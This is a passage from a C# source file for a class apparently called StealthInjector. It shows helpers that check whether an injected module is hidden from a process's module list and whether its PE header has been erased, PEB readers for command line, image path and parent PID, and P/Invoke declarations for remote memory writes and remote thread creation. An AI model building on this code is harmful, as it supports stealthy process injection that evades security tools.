                    string.Equals(name.ToString(), module, StringComparison.OrdinalIgnoreCase))
                    return (ulong)modules[index].ToInt64();
            }
        }
        catch (Exception) { }
        return null;
    }

    internal static byte[] Resource(string name)
    {
        using Stream stream = typeof(StealthInjector).Assembly.GetManifestResourceStream(name)
            ?? throw new InvalidOperationException("缺少内嵌资源 " + name);
        using var memory = new MemoryStream();
        stream.CopyTo(memory);
        return memory.ToArray();
    }

    // ---- 诊断辅助；界面与自检用 ----

    public static bool IsModuleHidden(int pid, ulong moduleBase)
    {
        IntPtr process = OpenProcess(0x0400 | 0x0010, false, pid);
        if (process == IntPtr.Zero) return false;
        try
        {
            IntPtr[] modules = new IntPtr[2048];
            if (!EnumProcessModulesEx(process, modules, (uint)(modules.Length * IntPtr.Size), out uint needed, 0x03)) return false;
            int count = Math.Min(modules.Length, (int)(needed / (uint)IntPtr.Size));
            for (int index = 0; index < count; index++)
                if ((ulong)modules[index].ToInt64() == moduleBase) return false;
            return true;
        }
        finally { CloseHandle(process); }
    }

    public static bool HeadersErased(int pid, ulong moduleBase)
    {
        IntPtr process = OpenProcess(0x0400 | 0x0010, false, pid);
        if (process == IntPtr.Zero) return false;
        try
        {
            byte[] head = new byte[2];
            return ReadProcessMemory(process, (IntPtr)moduleBase, head, 2, out nuint read) && read == 2 &&
                   (head[0] != (byte)'M' || head[1] != (byte)'Z');
        }
        finally { CloseHandle(process); }
    }

    public static string ReadPebCommandLine(int pid) => ReadPebProcessParameter(pid, 0x70);
    public static string ReadPebImagePath(int pid) => ReadPebProcessParameter(pid, 0x60);

    private static string ReadPebProcessParameter(int pid, int offset)
    {
        IntPtr process = OpenProcess(0x0400 | 0x0010, false, pid);
        if (process == IntPtr.Zero) return "";
        try
        {
            if (!TryReadPeb(process, out ulong peb) || !TryReadU64(process, peb + 0x20, out ulong parameters)) return "";
            return ReadRemoteUnicodeString(process, parameters + (ulong)offset);
        }
        finally { CloseHandle(process); }
    }

    // PEB.Ldr.InMemoryOrderModuleList 第一项即主模块（exe）的完整路径。
    public static string ReadPebMainModuleName(int pid)
    {
        IntPtr process = OpenProcess(0x0400 | 0x0010, false, pid);
        if (process == IntPtr.Zero) return "";
        try
        {
            if (!TryReadPeb(process, out ulong peb) || !TryReadU64(process, peb + 0x18, out ulong ldr) || ldr == 0) return "";
            if (!TryReadU64(process, ldr + 0x20, out ulong first) || first == 0) return "";
            return ReadRemoteUnicodeString(process, first - 0x10 + 0x48);
        }
        finally { CloseHandle(process); }
    }

    private static bool TryReadPeb(IntPtr process, out ulong peb)
    {
        peb = 0;
        byte[] info = new byte[48];
        if (NtQueryInformationProcess(process, 0, info, info.Length, out _) < 0) return false;
        peb = BinaryPrimitives.ReadUInt64LittleEndian(info.AsSpan(8));
        return peb != 0;
    }

    private static bool TryReadU64(IntPtr process, ulong address, out ulong value)
    {
        byte[] buffer = new byte[8];
        if (!ReadProcessMemory(process, (IntPtr)address, buffer, 8, out nuint read) || read != 8) { value = 0; return false; }
        value = BinaryPrimitives.ReadUInt64LittleEndian(buffer);
        return true;
    }

    private static string ReadRemoteUnicodeString(IntPtr process, ulong address)
    {
        byte[] header = new byte[16];
        if (!ReadProcessMemory(process, (IntPtr)address, header, 16, out nuint read) || read != 16) return "";
        ushort length = BinaryPrimitives.ReadUInt16LittleEndian(header);
        ulong buffer = BinaryPrimitives.ReadUInt64LittleEndian(header.AsSpan(8));
        if (length == 0 || length > 4096 || buffer == 0) return "";
        byte[] text = new byte[length];
        if (!ReadProcessMemory(process, (IntPtr)buffer, text, length, out read) || read != length) return "";
        return Encoding.Unicode.GetString(text);
    }

    public static int GetParentPid(int pid)
    {
        IntPtr process = OpenProcess(0x0400 | 0x1000, false, pid);
        if (process == IntPtr.Zero) return 0;
        try
        {
            byte[] info = new byte[48];
            if (NtQueryInformationProcess(process, 0, info, info.Length, out _) < 0) return 0;
            return (int)BinaryPrimitives.ReadUInt64LittleEndian(info.AsSpan(40));
        }
        finally { CloseHandle(process); }
    }

    // ---- P/Invoke ----

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr OpenProcess(uint access, bool inheritHandle, int processId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr OpenThread(uint access, bool inheritHandle, uint threadId);

    [DllImport("kernel32.dll")]
    private static extern uint GetCurrentThreadId();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr handle);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern uint SuspendThread(IntPtr thread);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern uint ResumeThread(IntPtr thread);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool GetThreadContext(IntPtr thread, IntPtr context);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool SetThreadContext(IntPtr thread, IntPtr context);

    [DllImport("user32.dll")]
    private static extern uint GetWindowThreadProcessId(IntPtr window, out uint processId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr VirtualAllocEx(IntPtr process, IntPtr address, nuint size, uint allocationType, uint protection);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualFreeEx(IntPtr process, IntPtr address, nuint size, uint freeType);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualProtectEx(IntPtr process, IntPtr address, nuint size, uint protection, out uint oldProtection);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool WriteProcessMemory(IntPtr process, IntPtr address, byte[] buffer, nuint size, out nuint written);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool ReadProcessMemory(IntPtr process, IntPtr address, byte[] buffer, nuint size, out nuint read);

    [DllImport("kernel32.dll", EntryPoint = "CreateRemoteThread", SetLastError = true)]
    private static extern IntPtr CreateRemoteThreadApi(IntPtr process, IntPtr attributes, nuint stackSize, IntPtr start, IntPtr parameter, uint flags, out uint threadId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern uint WaitForSingleObject(IntPtr handle, uint milliseconds);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool GetExitCodeThread(IntPtr thread, out uint exitCode);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool IsWow64Process(IntPtr process, out bool wow64);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool IsWow64Process2(IntPtr process, out ushort processMachine, out ushort nativeMachine);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr GetModuleHandleW(string module);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr LoadLibraryW(string path);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool GetModuleHandleExW(uint flags, IntPtr address, out IntPtr module);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern uint GetModuleFileNameW(IntPtr module, StringBuilder name, int size);

    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr GetProcAddress(IntPtr module, string name);

    [DllImport("kernel32.dll", EntryPoint = "GetProcAddress", SetLastError = true)]
    private static extern IntPtr GetProcAddressOrdinal(IntPtr module, IntPtr ordinal);

    [DllImport("psapi.dll", SetLastError = true)]
    private static extern bool EnumProcessModulesEx(IntPtr process, [Out] IntPtr[] modules, uint size, out uint needed, uint filter);

    [DllImport("psapi.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern uint GetModuleBaseNameW(IntPtr process, IntPtr module, StringBuilder name, int size);

    [StructLayout(LayoutKind.Sequential)]
    private struct MODULEINFO { public IntPtr lpBaseOfDll; public uint SizeOfImage; public IntPtr EntryPoint; }

    [DllImport("psapi.dll", SetLastError = true)]
    private static extern bool GetModuleInformation(IntPtr process, IntPtr module, out MODULEINFO info, uint size);

    [DllImport("ntdll.dll")]
    private static extern int NtCreateThreadEx(out IntPtr thread, uint access, IntPtr objectAttributes, IntPtr process,
        IntPtr startAddress, IntPtr parameter, uint flags, UIntPtr zeroBits, UIntPtr stackSize, UIntPtr maximumStackSize, IntPtr attributeList);

    [DllImport("ntdll.dll")]
    private static extern int NtQueryInformationProcess(IntPtr process, int informationClass, byte[] buffer, int length, out int returnLength);
}
